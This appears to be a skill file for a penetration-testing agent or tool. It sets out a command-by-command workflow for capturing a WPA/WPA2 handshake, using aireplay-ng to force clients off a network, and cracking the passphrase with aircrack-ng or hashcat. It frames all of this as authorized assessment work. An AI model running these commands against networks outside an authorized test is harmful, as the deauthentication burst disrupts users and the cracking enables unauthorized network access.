# Wi-Fi Handshake Capture & Crack

> Capture a WPA/WPA2 4-way handshake from an in-scope AP and attempt to recover the passphrase from a wordlist.

## When to use this skill

The target is a Wi-Fi network you have explicit written authorization to test, and the goal is
assessing passphrase strength (weak/guessable PSK). Requires a wireless adapter capable of monitor
mode and packet injection, attached and selected in the Targets/adapter picker.

## Workflow

1. **Identify the adapter and target.**
   - `iw dev` — list wireless interfaces.
   - `airmon-ng check kill` — stop processes that interfere with monitor mode.
2. **Enable monitor mode.**
   - `airmon-ng start <iface>` — e.g. `airmon-ng start wlan1`, producing `wlan1mon`.
3. **Survey for the target AP.**
   - `airodump-ng <mon-iface>` — note the BSSID and channel of the authorized target.
4. **Capture on the target channel only.**
   - `airodump-ng -c <channel> --bssid <bssid> -w capture <mon-iface>`
5. **Encourage a handshake (optional, only against the authorized AP/clients).**
   - `aireplay-ng -0 5 -a <bssid> <mon-iface>` — deauth burst to force a reconnect/handshake.
6. **Confirm the handshake was captured.**
   - `aircrack-ng capture-01.cap` — reports "1 handshake" if successful.
7. **Attempt to crack it against a wordlist.**
   - `aircrack-ng -w <wordlist.txt> -b <bssid> capture-01.cap`
   - For GPU-accelerated cracking, convert and use hashcat instead:
     `hcxpcapngtool -o hash.hc22000 capture-01.cap` then
     `hashcat -m 22000 hash.hc22000 <wordlist.txt>`
8. **Record the result** (cracked or not, time taken, wordlist used) in the Target's notes for the
   client report.

## Notes

- Deauth/injection only against BSSIDs and clients within the written scope.
- If the AP uses WPA3/SAE, this handshake-based approach does not apply — note that instead of
  forcing it.
- This file is user-editable: adjust channel-lock behavior, add a default wordlist path, or change
  the cracking tool preference to fit your usual kit.
